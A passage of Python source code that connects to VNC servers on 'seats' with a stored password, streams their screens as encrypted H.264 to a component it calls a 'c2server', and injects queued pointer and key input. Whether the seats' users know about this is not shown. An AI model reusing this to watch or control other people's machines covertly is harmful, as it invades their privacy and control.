            nonlocal ok_cnt
            keyc = c.get("key")
            if not keyc:
                return
            if sk in _hot_seat_names():
                return
            if _resolve_seat(sk, keyc, tok, hot_names=hot):
                with ok_lock:
                    ok_cnt += 1

        ths = [threading.Thread(target=_one, args=(sk, c)) for sk, c in batch]
        for t in ths: t.start()
        for t in ths: t.join()

        dump_winhips_roster()
        return ok_cnt
    except Exception as e:
        import traceback
        print(f"[probe] ERR {type(e).__name__}: {str(e)[:70]}", flush=True)
        print(f"[probe] ERR TB {traceback.format_exc()[-400:]}", flush=True)
        return 0

def roster_sync_loop():
    roster_sync_once()
    while True:
        time.sleep(4)
        roster_sync_once()

def resolve_probe_loop():
    resolve_probe_once()
    while True:
        PROBE_EVENT.wait(timeout=8)
        PROBE_EVENT.clear()
        resolve_probe_once()

# ============================ RFB (robust) ============================
class RFB:
    """websocket 위 RFB 스트림. read(n)는 정확히 n바이트(타임아웃 시 None).
       wait_update()는 비-FramebufferUpdate 메시지 본문까지 소비해 desync를 방지."""
    def __init__(s, w):
        s.w = w; s.b = bytearray(); s.pos = 0; s.W = 0; s.H = 0; s.resized = False
        s.z = zlib.decompressobj()   # ZLIB 인코딩 연속 스트림 (spec: rect/업데이트 간 유지)
        s.enc_fail = False           # 인코딩 디코드 실패 → 좌석을 Raw 폴백시키는 플래그
    def _f(s, n, t=30):
        s.w.settimeout(t); e = time.time() + t
        while (len(s.b) - s.pos) < n and time.time() < e:
            try:
                c = s.w.recv()
                if c is None or c == b'': break
                if isinstance(c, str): c = c.encode()
                s.b.extend(c)
            except: break
        return (len(s.b) - s.pos) >= n
    def read(s, n, t=30):
        if not s._f(n, t): return None
        start = s.pos
        end = start + n
        o = bytes(s.b[start:end])
        s.pos = end
        if s.pos == len(s.b):
            s.b.clear(); s.pos = 0
        elif s.pos >= 65536:
            del s.b[:s.pos]; s.pos = 0
        return o
    def send(s, d):
        if isinstance(d, str): d = d.encode()
        s.w.send(d, opcode=2)

    def _skip(s, n, t=FULL_TIMEOUT):
        return s.read(n, t) is not None

    def send_pointer(s, x, y, mask=0):
        s.send(struct.pack(">BBHHHBB", 5, mask, 0, x, y, 0, 0))

    def send_key(s, keysym, down):
        s.send(struct.pack(">BBxxI", 4, 1 if down else 0, keysym))

    def request_update(s, W, H, incremental):
        s.send(struct.pack(">BBHHHH", 3, 1 if incremental else 0, 0, 0, W, H))

    def enable_continuous(s, W, H, on=True):
        """EnableContinuousUpdates(client msg 150). 지원 서버는 변화 시 자체 푸시."""
        s.send(struct.pack(">BBHHHH", 150, 1 if on else 0, 0, 0, W, H))

    def wait_update(s, fb, W, H, first_timeout, body_timeout=FULL_TIMEOUT):
        """FramebufferUpdate 도착까지 서버 메시지를 소비 (요청 전송은 호출자 책임).
           반환: 'ok'(업데이트 반영) | 'resize' | 'idle'(무응답, 프레임 유지) | None(연결 사망→재연결)."""
        while True:
            mt = s.read(1, first_timeout)
            if mt is None:
                return "idle"
            t = mt[0]
            if t == 0:                 # FramebufferUpdate
                if not s._read_update(fb, W, H, body_timeout):
                    return None
                return "resize" if s.resized else "ok"
            elif t == 1:               # SetColourMapEntries: 1pad + 2first + 2count + count*6
                if not s._skip(1): return None
                h = s.read(2, body_timeout)
                if h is None: return None
                cnt = struct.unpack(">H", h)[0]
                if not s._skip(2, body_timeout): return None   # first-colour
                if not s._skip(cnt * 6, body_timeout): return None
            elif t == 3:               # ServerCutText: 3pad + 4len + text
                if not s._skip(3): return None
                h = s.read(4, body_timeout)
                if h is None: return None
                ln = struct.unpack(">I", h)[0]
                if not s._skip(ln, body_timeout): return None
            elif t in (2, 150):        # Bell(1B) / EndOfContinuousUpdates(1B) — 본문 없음
                pass
            elif t == 252:             # winhips 확장(관측): 1pad + 2sub; sub==771 → 1+4+4+len
                if not s._skip(1): return None
                h = s.read(2, body_timeout)
                if h is None: return None
                sub = struct.unpack(">H", h)[0]
                if sub == 771:
                    if not s._skip(1): return None
                    h = s.read(4, body_timeout)
                    if h is None: return None
                    clen = struct.unpack(">I", h)[0]
                    if not s._skip(4): return None
                    if not s._skip(clen, body_timeout): return None
                # 그 외 sub는 무시 (다음 메시지 헤더로 진행)
            else:
                return None            # 미지 메시지 → 동기화 불가 → 재연결

    def next_update(s, fb, W, H, incremental, idle_timeout=POLL_IDLE, body_timeout=FULL_TIMEOUT):
        """폴링 모드: FrameBufferUpdateRequest 전송 후 wait_update."""
        s.request_update(W, H, incremental)
        return s.wait_update(fb, W, H, idle_timeout if incremental else FULL_TIMEOUT, body_timeout)

    def _blit(s, fb, W, x, y, rw, rh, d):
        if x == 0 and rw == W:
            dd = y * W * 4
            fb[dd:dd + rh * W * 4] = d
            return
        row_b = rw * 4
        stride = W * 4
        for yy in range(rh):
            ss = yy * row_b; dd = (y + yy) * stride + x * 4
            fb[dd:dd + row_b] = d[ss:ss + row_b]

    def _read_update(s, fb, W, H, t):
        if s.read(1, t) is None: return False          # padding
        h = s.read(2, t)
        if h is None: return False
        nr = struct.unpack(">H", h)[0]
        s.resized = False
        newW, newH = W, H
        for _ in range(nr):
            hh = s.read(12, t)
            if hh is None: return False
            x, y, rw, rh, enc = struct.unpack(">HHHHi", hh)
            if enc == 0:                                # Raw
                d = s.read(rw * rh * 4, t)
                if d is None: return False
                s._blit(fb, W, x, y, rw, rh, d)
            elif enc == 6:                              # ZLIB (연속 zlib 스트림, rect당 4B 길이)
                h4 = s.read(4, t)
                if h4 is None: return False
                clen = struct.unpack(">I", h4)[0]
                blob = s.read(clen, t)
                if blob is None: return False
                try:
                    d = s.z.decompress(blob)
                except Exception:
                    s.enc_fail = True                  # 스트림 desync → 좌석 Raw 폴백
                    return False
                need = rw * rh * 4
                if len(d) != need:                     # 정확히 한 rect 분량이어야 함(아니면 desync)
                    s.enc_fail = True
                    return False
                s._blit(fb, W, x, y, rw, rh, d)
            elif enc == 1:                              # CopyRect (src x,y 4B)
                src = s.read(4, t)
                if src is None: return False
                sx, sy = struct.unpack(">HH", src)
                for yy in range(rh):
                    soff = ((sy + yy) * W + sx) * 4
                    doff = ((y + yy) * W + x) * 4
                    fb[doff:doff + rw * 4] = fb[soff:soff + rw * 4]
            elif enc == -239:                           # RichCursor pseudo
                sz = rw * rh * 4 + ((rw + 7) // 8) * rh
                if not s._skip(sz, t): return False
            elif enc == -240:                           # XCursor pseudo
                sz = rw * rh * 4 + ((rw + 7) // 8) * rh + 6
                if not s._skip(sz, t): return False
            elif enc == -224:                           # LastRect → 종료 (본문 없음)
                break
            elif enc == -223:                           # DesktopSize: 본문 없음 — 헤더 rw/rh가 새 크기
                if rw > 0 and rh > 0 and (rw, rh) != (W, H):
                    newW, newH = rw, rh
            else:
                return False                            # 미지 인코딩 → 길이 불명 → 재연결
        if (newW, newH) != (W, H):
            s.W, s.H = newW, newH
            s.resized = True
        return True


def rfb_connect(host, port, use_zlib=True, transit=None):
    pre = b""
    if transit:
        ws, pre = _transit_connect(host, port, transit)
        if ws is None:
            print(f"[rfb] transit connect FAIL {host}:{port}", flush=True)
            return None
    else:
        try:
            ws = websocket.create_connection(f"ws://{host}:{port}", timeout=10)
        except Exception as e:
            print(f"[rfb] connect EXC {host}:{port} {type(e).__name__}: {str(e)[:50]}", flush=True)
            return None
    _nodelay(ws)                                        # v3: Nagle 해제 — 소형 요청 지연 제거
    r = RFB(ws)
    if pre: r.b.extend(pre)                             # transit 핸드셰이크 잔여 바이트
    try:
        ver = r.read(12)
        if not ver or ver[:4] != b"RFB ": return None
        r.send("RFB 003.008\n")
        n = r.read(1)
        if n is None: return None
        n = n[0]; r.read(n); r.send(b'\x02')
        chal = r.read(16)
        if chal is None: return None
        r.send(vnc_auth(chal, PW))
        res = r.read(4)
        if res is None or struct.unpack(">I", res)[0] != 0:
            return None
        r.send(b'\x01')
        si = r.read(24)
        if si is None: return None
        W, H = struct.unpack(">HH", si[:4]); pf = si[4:20]
        nl = struct.unpack(">I", si[20:24])[0]
        r.read(nl)
        r.W, r.H = W, H
        # SetPixelFormat(서버 포맷 그대로) + SetEncodings(ZLIB 우선, 미지원이면 Raw로 내려옴)
        r.send(b'\x00\x00\x00\x00' + pf)
        encs = ([6, 0] if use_zlib else [0]) + [1, -239, -240, -224, -223]
        r.send(struct.pack(">BxH", 2, len(encs)) + b"".join(struct.pack(">i", e) for e in encs))
        return r, W, H
    except Exception:
        try: ws.close()
        except Exception: pass
        return None


def wake(r):
    return  # view-only: 검정은 아티팩트(fact#487), 좌석 사용중이라 키 주입 제거 (하위 호환용 stub)
    r.send(struct.pack(">BBxxI",4,1,0xFFEB)); r.send(struct.pack(">BBxxI",4,0,0xFFEB)); time.sleep(0.5)
    r.send(struct.pack(">BBxxI",4,1,0xFF1B)); r.send(struct.pack(">BBxxI",4,0,0xFF1B)); time.sleep(0.8)


# ============================ H264 fMP4 인코더 ============================
def avc_codec_string(init_bytes):
    """init 세그먼트(ftyp+moov)의 avcC 박스에서 codec 문자열(avc1.PPCCLL) 추출."""
    i = init_bytes.find(b"avcC")
    if i < 0 or i + 8 >= len(init_bytes):
        return "avc1.42E01E"
    prof = init_bytes[i + 5]; compat = init_bytes[i + 6]; lvl = init_bytes[i + 7]
    return "avc1.%02X%02X%02X" % (prof, compat, lvl)


def _fmp4_has_idr(seg):
    """fMP4 미디어 세그먼트의 mdat 안에서 H.264 IDR(NAL type 5) 포함 여부를 빠르게 판별."""
    i = 0
    n = len(seg)
    while i + 8 <= n:
        sz = struct.unpack(">I", seg[i:i + 4])[0]
        if sz < 8 or i + sz > n:
            return False
        if seg[i + 4:i + 8] == b"mdat":
            p = i + 8
            end = i + sz
            while p + 4 <= end:
                nl = struct.unpack(">I", seg[p:p + 4])[0]
                p += 4
                if nl <= 0 or p + nl > end:
                    return False
                if (seg[p] & 0x1F) == 5:
                    return True
                p += nl
            return False
        i += sz
    return False


class H264Streamer:
    """raw bgr0 프레임을 stdin으로 받아 ffmpeg(libx264, fragmented MP4)로 인코딩.
       stdout의 fMP4를 박스 단위로 파싱해 (init / media) 세그먼트를 큐에 적재.
       drain()은 (kind, bytes, codec) 리스트를 반환.
       v3/v4.5: out 큐 상한 — 지연 누적 시 최신 IDR 이전의 낡은 media 백로그를 일괄 폐기(init 보존)."""
    OUT_MAX = 8
    def __init__(self, w, h, fps=H264_FPS, target_w=SCALE[0]):
        self.w, self.h, self.fps = w, h, fps
        self.out = []
        self.lock = threading.Lock()
        self._buf = b""
        self._init = b""
        self._init_done = False
        self._cur = None
        self._stop = False
        tw = min(target_w, w)
        gop = int(os.environ.get("C2_GOP") or 5)  # 키프레임 간격(프레임수) — 초저지연 기본 5(≈333ms@15fps), 재접속 복구용으로만 존재
        cmd = [FFMPEG, "-hide_banner", "-loglevel", "error",
               "-f", "rawvideo", "-pixel_format", "bgr0",
               "-video_size", f"{w}x{h}", "-framerate", str(fps), "-i", "pipe:0",
               "-an", "-c:v", "libx264", "-preset", "ultrafast", "-tune", "zerolatency",
               "-pix_fmt", "yuv420p",
               "-g", str(gop), "-keyint_min", str(gop), "-sc_threshold", "0",
               "-refs", "1", "-bf", "0", "-threads", "1",
               "-vf", f"scale={tw}:-2",
               "-f", "mp4", "-movflags", "frag_keyframe+empty_moov+default_base_moof",
               "-frag_duration", str(C2_FRAG_MS * 1000),
               "pipe:1"]
        self.proc = subprocess.Popen(cmd, stdin=subprocess.PIPE, stdout=subprocess.PIPE,
                                     stderr=subprocess.DEVNULL, bufsize=0)
        with _PROCS_LOCK:
            _PROCS.add(self.proc)
        self._reader = threading.Thread(target=self._read_loop, daemon=True)
        self._reader.start()

    def feed(self, raw_bytes):
        try:
            self.proc.stdin.write(raw_bytes)
            self.proc.stdin.flush()
        except Exception:
            self._stop = True

    def drain(self):
        with self.lock:
            items = self.out; self.out = []
        return items

    def stop(self):
        self._stop = True
        try: self.proc.stdin.close()
        except Exception: pass
        try: self.proc.terminate()
        except Exception: pass
        try:
            self.proc.wait(timeout=3)   # reap — 미회수면 defunct 잔존
        except Exception:
            try: self.proc.kill()       # TERM 무시 시 강제 — 자식 잔존은 CPU 누수
            except Exception: pass
            try: self.proc.wait(timeout=2)
            except Exception: pass
        with _PROCS_LOCK:
            _PROCS.discard(self.proc)

    def _read_loop(self):
        try:
            while not self._stop:
                chunk = self.proc.stdout.read(65536)
                if not chunk:
                    break
                self._buf += chunk
                self._parse()
        except Exception:
            pass
        try:
            self._parse(final=True)
        except Exception:
            pass

    def _parse(self, final=False):
        while True:
            if len(self._buf) < 8:
                break
            size = struct.unpack(">I", self._buf[0:4])[0]
            typ = self._buf[4:8]
            hdr = 8
            if size == 1:
                if len(self._buf) < 16: break
                size = struct.unpack(">Q", self._buf[8:16])[0]
                hdr = 16
            if size == 0:
                break                          # EOF 박스 — live에서는 미발생
            if len(self._buf) < size:
                break
            box = self._buf[:size]
            self._buf = self._buf[size:]
            self._process(typ, box)

    def _process(self, typ, box):
        if typ in (b"ftyp", b"moov"):
            self._init += box
            if typ == b"moov":
                self._emit_init()
        elif typ == b"moof":
            if self._cur is not None:
                self._emit_seg()
            self._cur = [box]
        elif typ == b"mdat":
            if self._cur is not None:
                self._cur.append(box)
                self._emit_seg()
                self._cur = None
        # sidx / mfra 등은 무시

    def _emit_init(self):
        if self._init_done or not self._init:
            return
        self._init_done = True
        codec = avc_codec_string(self._init)
        with self.lock:
            self.out.append(("init", self._init, codec))

    def _emit_seg(self):
        if self._cur is None:
            return
        data = b"".join(self._cur)
        self._cur = None
        is_idr = _fmp4_has_idr(data)
        with self.lock:
            if len(self.out) >= self.OUT_MAX:
                inits = [it for it in self.out if it[0] == "init"]
                medias = [it for it in self.out if it[0] == "media"]
                if is_idr:
                    # 새 세그먼트 자체가 IDR이면 기존 낡은 media 백로그를 전부 버리고 즉시 최신으로 스냅
                    self.out = inits
                else:
                    # 기존 백로그 중 가장 최신 IDR 이전만 제거해 디코드 깨짐 없이 지연 최소화
                    last_idr = -1
                    for idx in range(len(medias) - 1, -1, -1):
                        if _fmp4_has_idr(medias[idx][1]):
                            last_idr = idx
                            break
                    if last_idr > 0:
                        self.out = inits + medias[last_idr:]
                    elif medias:
                        self.out = inits + medias[1:]
                    else:
                        self.out = self.out[1:]
            self.out.append(("media", data, ""))


# ============================ 좌석 루프 ============================
STREAM_GEN = {}          # agent_id → 스트림 세대(generation). 재연결(새 ffmpeg)마다 증가
STREAM_GEN_LOCK = threading.Lock()

def _next_stream_gen(agent_id):
    with STREAM_GEN_LOCK:
        g = STREAM_GEN.get(agent_id, 0) + 1
        STREAM_GEN[agent_id] = g
        return g

def seat_loop(name):
    agent_id = f"onpxe-{name}"
    print(f"[{name}] seat thread start", flush=True)
    with SEAT_THREADS_LOCK:
        if name in SEAT_THREADS:
            print(f"[{name}] duplicate spawn skip", flush=True)
            return
        SEAT_THREADS.add(name)
    try:
        LATEST = {"ok": False}; wlock = threading.Lock()
        box = [None]                  # box[0] = (skey, ws) 원자적 쌍
        slock = threading.Lock()      # push/heartbeat/command 간 send 직렬화

        # ---- 좌석 공유 상태 (RFB 수신 → 인코더 공급 브리지) ----
        class _St: pass
        stt = _St()
        stt.lock = threading.Lock()
        stt.fb = None                 # bytearray(W*H*4) — RFB 스레드가 발행
        stt.fb_snap = None            # 불변 bytes 스냅샷 — RFB 갱신 시 1회 생성, feed_loop는 O(1) 참조 (매 프레임 8.29MB 복사 제거)
        stt.W = 0; stt.H = 0
        stt.dirty = 0                 # 반영된 업데이트 누적 (frame 번호 대용)
        stt.rfb_alive = False
        stt.reset_evt = threading.Event()   # RFB (재)연결/리사이즈 → 인코더 리빌드 신호
        stt.feed_wake = threading.Event()   # feed_loop 즉시 기상(1s 슬립 갇힘 제거 — 실측 889ms 단축)
        stt.want_stream = threading.Event() # 온디맨드 게이트 — stream_start 수신 시에만 RFB/인코더 구동
        stt.stream_deadline = 0.0           # 킵얼라이브(stream_start) 갱신 만료 시점 — 경과 시 게이트 해제
        stt.start_ts = 0.0                  # 콜드스타트 TTFF 계측 기준(monotonic)
        stt.rfb_ok_ts = 0.0
        stt.first_fb_ts = 0.0
        stt.first_seg_logged = False
        stt.rfb_thread = None               # rfb 수신 스레드 핸들 — stream_start 시 사망 재스폰 판정용
        stt.rfb_gen = 0                     # rfb 스레드 세대 — 교체 시 증가. 옛 스레드는 세대 불일치로 자진 종료 (교체 시 더블 루프 방지)
        stt.last_recv_ts = time.time()   # RFB 수신 성공 시각 (프로브 응답 포함) — 정적 화면 프로브 생존 확인용
        stt.last_seg_ts = 0.0            # 미디어 세그먼트 ws 송출 성공 시각 — 복구 후 seq 증가 검증용
        stt.recover_count = 0            # 정체 복구 시도 횟수 (RECOVER_WINDOW 내 누적)
        stt.recover_window_start = 0.0
        stt.recover_since_ts = 0.0       # 마지막 정체 복구(재연결) 시각
        stt.closed = threading.Event()   # seat_loop 종료 신호 — 하위 스레드 동반 종료(좌석 재입장마다 feed_loop 누수 254개 실측 2026-10-16)
        stt.rfb_ws = None                # 현재 열린 RFB 소켓 — stream_stop/LRU 회수 시 60s recv 블로킹 즉시 해제용
        def _close_rfb():
            rw_ = stt.rfb_ws
            stt.rfb_ws = None
            if rw_ is not None:
                try: rw_.close()
                except Exception: pass
        stt.close_rfb = _close_rfb
        def _close_ws():
            e_ = box[0]
            box[0] = None
            if e_:
                try: e_[1].close()
                except Exception: pass
        stt.close_ws = _close_ws
        with STT_BY_NAME_LOCK:
            STT_BY_NAME[name] = stt

        def _note_recovery(reason):
            """정체 복구 1회 기록. 한도 초과 시 want_stream 해제하고 False 반환."""
            now = time.time()
            if stt.recover_window_start == 0.0 or now - stt.recover_window_start > RECOVER_WINDOW:
                stt.recover_window_start = now
                stt.recover_count = 0
            stt.recover_count += 1
            stt.recover_since_ts = now
            if stt.recover_count > RECOVER_LIMIT:
                stt.want_stream.clear()
                print(f"[{name}] 정체 복구 한도 초과({RECOVER_LIMIT}회/{RECOVER_WINDOW:.0f}s) — 스트림 중단 ({reason})", flush=True)
                return False
            print(f"[{name}] 정체 복구 {stt.recover_count}/{RECOVER_LIMIT} ({reason}) — rfb 재연결", flush=True)
            return True

        # ---- 송출 대기 큐 (feed → push) ----
        pushq = []
        pq_cond = threading.Condition()
        def _pushq_put(item):
            with pq_cond:
                if len(pushq) >= PUSHQ_MAX:
                    inits = [it for it in pushq if it[1] == "init"]
                    medias = [it for it in pushq if it[1] == "media"]
                    if item[1] == "media" and _fmp4_has_idr(item[2]):
                        pushq[:] = inits
                    else:
                        last_idr = -1
                        for idx in range(len(medias) - 1, -1, -1):
                            if _fmp4_has_idr(medias[idx][2]):
                                last_idr = idx
                                break
                        if last_idr > 0:
                            pushq[:] = inits + medias[last_idr:]
                        elif medias:
                            pushq[:] = inits + medias[1:]
                        else:
                            pushq.pop(0)
                pushq.append(item)
                pq_cond.notify()
        def _pushq_get(timeout=1.0):
            with pq_cond:
                if not pushq:
                    pq_cond.wait(timeout)
                return pushq.pop(0) if pushq else None
        def _pushq_clear():
            with pq_cond:
                pushq.clear()

        def _push_segment(gen, kind, data, codec, seq):
            e = box[0]
            if not e: return
            skey, ws = e
            # v4: 0xB1 바이너리 프레임 — base64/sha256/이중JSON 제거. 무결성은 GCM 태그가 담당.
            bkind = BIN_KIND_INIT if kind == "init" else BIN_KIND_MEDIA
            frame = bin_stream_frame(bkind, gen, seq if kind != "init" else 0,
                                     codec if kind == "init" else "", data)
            try:
                with slock:
                    ws.send(bytes([BIN_STREAM_MAGIC]) + seal_raw(skey, frame), opcode=2)
                if bkind == BIN_KIND_MEDIA:
                    stt.last_seg_ts = time.time()
                    if not stt.first_seg_logged and stt.start_ts > 0.0:
                        stt.first_seg_logged = True
                        now_m = time.monotonic()
                        tot_ms = int((now_m - stt.start_ts) * 1000)
                        rfb_ms = int((stt.rfb_ok_ts - stt.start_ts) * 1000) if stt.rfb_ok_ts >= stt.start_ts else -1
                        fb_ms = int((stt.first_fb_ts - stt.start_ts) * 1000) if stt.first_fb_ts >= stt.start_ts else -1
                        print(f"[{name}] TTFF first-media +{tot_ms}ms (rfb=+{rfb_ms}ms fb=+{fb_ms}ms seq={seq})", flush=True)
                # LED init 게이트: 새 세대의 init가 실제 송출돼야 스트림 생존으로 표시
                if bkind == BIN_KIND_INIT:
                    stt.init_payload = (data, codec, gen)   # 재등록 시 init 재송출용 — c2server ring 리셋 대비
                    with wlock: LATEST["ok"] = True
            except Exception as ex:
                if isinstance(ex, websocket.WebSocketConnectionClosedException):
                    box[0] = None
                    try: ws.close()   # 반사경 죽음(root cause: recv 블록 탈출) — 소켓 폐쇄로 recv 예외 → 재등록 루프 복귀
                    except Exception: pass
                with wlock: LATEST["ok"] = False
                print(f"[{name}] push EXC {type(ex).__name__}: {str(ex)[:60]}", flush=True)

        # ---- 스레드 1: RFB 수신 (continuous 우선, 폴링 폴백) ----
        def rfb_loop(my_gen):
            fail_n = 0
            while True:
                if stt.closed.is_set() or not _has_seat(name) or stt.rfb_gen != my_gen:
                    print(f"[{name}] rfb thread exit (좌석 무기록/세대 교체)", flush=True)
                    return
                if not stt.want_stream.is_set():
                    stt.want_stream.wait(timeout=0.5); continue
                with SEATS_LOCK: s_ = _seat_record(name)
                if not s_:
                    print(f"[{name}] rfb thread exit (좌석 치워짐, 유령 등록 차단)", flush=True)
                    break   # 치워진 좌석 (winhips에서 한게임 해제/퇴장) — 스레드 정지, 유령 등록 차단
                rr = rfb_connect(s_["host"], s_["port"], use_zlib=(name not in SEAT_NO_ZLIB), transit=s_.get("transit"))
                if not rr:
                    fail_n += 1
                    _marked_fail = False
                    if fail_n >= RFB_FAIL_MIN:
                        with STATE_LOCK:
                            if SEAT_DIRS.get(name, {}).get("status") != "fail":
                                SEAT_DIRS[name] = {"status": "fail", "ts": time.time()}
                                _marked_fail = True
                    if _marked_fail:
                        print(f"[{name}] rfb 연속 실패 {fail_n}회 → 목록 fail 마킹", flush=True)
                        dump_winhips_roster(force_notify=True)
                    if fail_n % 30 == 1:
                        print(f"[{name}] rfb 연결 실패 {s_['host']}:{s_['port']} (n={fail_n}) — 좌석 종단 확인 요망", flush=True)
                    # 시청 중(hot) 좌석은 resolve_probe_once가 스킵하므로, 연결 실패 시 즉시 직접 재해석해 포트 회전 복구
                    if (fail_n == 2 or fail_n % 10 == 0) and time.time() - getattr(stt, "last_rfb_reresolve", 0.0) > 8.0:
                        stt.last_rfb_reresolve = time.time()
                        def _hot_reresolve(_nm=name):
                            try:
                                tok_r = _winhips_get_token()
                                key_r = _find_row_key(tok_r, _nm) if tok_r else None
                                if key_r and _resolve_seat(_nm, key_r, tok_r, hot_names=_hot_seat_names()):
                                    dump_winhips_roster(force_notify=True)
                            except Exception as rex:
                                print(f"[{_nm}] rfb 실패 재해석 EXC {type(rex).__name__}: {str(rex)[:60]}", flush=True)
                        threading.Thread(target=_hot_reresolve, daemon=True).start()
                    PROBE_EVENT.set()
                    time.sleep(0.05 if fail_n < 3 else 1.0); continue   # 첫 2회는 즉시 재시도 — 브로커 예연 kill 빠른 회수
                fail_n = 0
                with STATE_LOCK:
                    _prev_st = SEAT_DIRS.get(name, {}).get("status")
                    SEAT_DIRS[name] = {"status": "ok", "ts": time.time()}
                if _prev_st != "ok":
                    dump_winhips_roster(force_notify=True)
                rfb, W, H = rr
                stt.rfb_ws = rfb.w
                with stt.lock:
                    _resized = (stt.W, stt.H) != (W, H) or stt.fb is None
                    stt.W, stt.H = W, H
                    stt.fb = bytearray(W * H * 4); stt.fb_snap = None; stt.dirty = 0
                if _resized:
                    stt.reset_evt.set()   # 해상도 변화/첫 연결만 리셋 — 같은 해상도 재연결은 세대 유지로 화면 이어짐
                    stt.feed_wake.set()   # ffmpeg 즉시 기상 (RFB 첫 프레임 수신과 병렬 초기화)
                stt.rfb_alive = True
                stt.rfb_ok_ts = time.monotonic()
                print(f"[{name}] rfb 연결 OK {W}x{H}", flush=True)
                stt.last_recv_ts = time.time()
                rfb_fb = bytearray(W * H * 4)      # RFB 스레드 전용 버퍼 (업데이트 단위로 stt.fb에 발행)
                n = 0
                idle_n = 0
                cont = USE_CONTINUOUS and (name not in SEAT_POLL_ONLY)
                cont_proven = False
                fast_retry = False
                if cont:
                    try: rfb.enable_continuous(W, H, True)
                    except Exception: cont = False
                try:
                    while True:
                        if not stt.want_stream.is_set() or stt.rfb_gen != my_gen:
                            break                     # stream_stop/TTL/세대 교체 → finally 경로로 소켓 정리
                        with INPUT_REQ_LOCK:
                            _acts = INPUT_REQ.pop(name, None) if name in INPUT_REQ else None
                        if _acts:
                            try:
                                for a in _acts:
                                    if a[0] == "p":
                                        rfb.send_pointer(a[1], a[2])
                                    elif a[0] == "k":
                                        rfb.send_key(a[1], a[2])
                                    elif a[0] == "w":
                                        time.sleep(a[1] / 1000.0)
                                with stt.lock:
                                    stt.last_recv_ts = time.time()
                                print(f"[{name}] input executed {len(_acts)} actions", flush=True)
                            except Exception as iex:
                                print(f"[{name}] input EXC {type(iex).__name__}: {str(iex)[:50]}", flush=True)
                        if cont:
                            res = rfb.wait_update(rfb_fb, W, H, first_timeout=CONT_TIMEOUT)
                        else:
                            res = rfb.next_update(rfb_fb, W, H, incremental=(n >= 2))
                        if res is None:
                            if getattr(rfb, "enc_fail", False):
                                SEAT_NO_ZLIB.add(name)
                                print(f"[{name}] ZLIB 디코드 실패 → Raw 폴백", flush=True)
                            break                     # 연결 사망 → 재연결
                        if res == "idle":
                            if cont and not cont_proven:
                                # continuous 활성화 후 푸시 무응답 → 미지원으로 판단, 폴링 전환(좌석 기억)
                                SEAT_POLL_ONLY.add(name); cont = False; fast_retry = True
                                print(f"[{name}] continuous 미지원 → poll 전환", flush=True)
                                continue
                            idle_n += 1
                            if cont:
                                if idle_n >= STALL_IDLE_PROBES:
                                    # 능동 프로브: full UpdateRequest — 정적 화면이어도 살아있는 서버는 빈 FramebufferUpdate로 응답함
                                    try:
                                        rfb.request_update(W, H, False)
                                    except Exception:
                                        break   # 전송 실패 → 연결 사망 → finally → 재연결
                                    pres = rfb.wait_update(rfb_fb, W, H, first_timeout=STALL_PROBE_TIMEOUT)
                                    if pres == "ok":
                                        stt.last_recv_ts = time.time()
                                        idle_n = 0
                                        continue            # 정적 화면 확인 — 생존, 계속 대기
                                    # idle/None(무응답·디코드 실패) → 연결 사망 판정. resize는 재연결 시 재협상.
                                    if _note_recovery("probe-no-response"):
                                        break   # finally → 외부 루프에서 want_stream 재확인 후 재연결
                                    break       # 한도 초과 → want_stream 해제됨 → finally 후 외부 루프 idle
                                continue              # 화면 정적 — 서버 푸시 계속 대기
                            # 폴링 모드: 무응답(idle_timeout 경과) 연속 → 응답 없는 연결.
                            # 방치 시 예외도 감지도 없는 무한 idle 루프 → rfb_alive=True로 화면 정지 (실측: 15프레임 정지 패턴)
                            if idle_n >= STALL_IDLE_PROBES:
                                if _note_recovery("poll-no-response"):
                                    print(f"[{name}] poll 무응답 {idle_n}회(≈{idle_n * POLL_IDLE:.0f}s) → 재연결", flush=True)
                                    break             # finally → 외부 루프에서 want_stream 재확인 후 재연결
                                break                 # 한도 초과 → want_stream 해제 → finally 후 외부 루프 idle
                            time.sleep(0.03)          # 폴링 모드 서버 부하 억제 (v2 0.15 → 0.03)
                            continue
                        if res == "resize":
                            W, H = rfb.W, rfb.H
                            rfb_fb = bytearray(W * H * 4)
                            with stt.lock:
                                stt.W, stt.H = W, H
                                stt.fb = bytearray(W * H * 4); stt.fb_snap = None; stt.dirty = 0
                            stt.reset_evt.set()
                            stt.feed_wake.set()
                            n = 0
                            print(f"[{name}] DesktopSize resize -> {W}x{H}", flush=True)
                            if cont:
                                try: rfb.enable_continuous(W, H, True)
                                except Exception: cont = False
                            continue
                        stt.last_recv_ts = time.time()
                        idle_n = 0
                        # ok — 업데이트 반영 완료 → 공유 프레임버퍼에 발행
                        if not cont and n == 0:
                            # 실측 팩트: 일부 좌석 VNC 첫 폴링 응답이 빈(올블랙) 업데이트. 실제 픽셀이 비었을 때만 폐기,
                            # 유효 화면이면 즉시 발행해 1920x1080 풀프레임 1왕복을 절감한다.
                            if not any(rfb_fb[::4096]):
                                n = 1
                                continue
                            n = 1
                        n += 1
                        if cont: cont_proven = True
                        snap_bytes = bytes(rfb_fb)
                        with stt.lock:
                            if stt.fb is not None:   # TTL/stop 직후 feed가 fb=None으로 초기화한 찰나 — TypeError('NoneType' item assign) 레이스 방어
                                stt.fb[:] = rfb_fb
                                stt.fb_snap = snap_bytes
                                stt.dirty += 1
                                _was_first = (stt.dirty == 1)
                            else:
                                _was_first = False
                        if _was_first:
                            stt.first_fb_ts = time.monotonic()
                            stt.feed_wake.set()   # 첫 실화면 도착 → feed_loop 0ms 즉시 인코딩
                except Exception as ex:
                    # 실측 팩트: continuous 미지원 서버는 revoke 시 소켓을 즉시 닫음 → next_update 예외.
                    # 무구조 예외는 rfb 스레드를 조용히 죽여 세대가 검정 프레임에 동결됨 → 재연결로 복귀.
                    print(f"[{name}] rfb EXC {type(ex).__name__}: {str(ex)[:60]}", flush=True)
                finally:
                    stt.rfb_alive = False
                    if stt.rfb_ws is rfb.w:
                        stt.rfb_ws = None
                    with wlock: LATEST["ok"] = False
                    try: rfb.w.close()
                    except Exception: pass
                if stt.closed.is_set() or not stt.want_stream.is_set() or stt.rfb_gen != my_gen:
                    continue
                time.sleep(0.1 if fast_retry else 1.0)
        # rfb_loop는 stream_start 시점에 온디맨드 스폰 — 사망 후 다음 stream_start에서 자동 재스폰

        # ---- 스레드 2: 인코더 공급 (monotonic 고정 fps — 정적 화면에서도 타임라인 유지) ----
        def feed_loop():
            st = None; gen = 0; seq = 0
            feed_iv = 1.0 / H264_FPS
            next_t = time.monotonic()
            while True:
                if stt.closed.is_set():
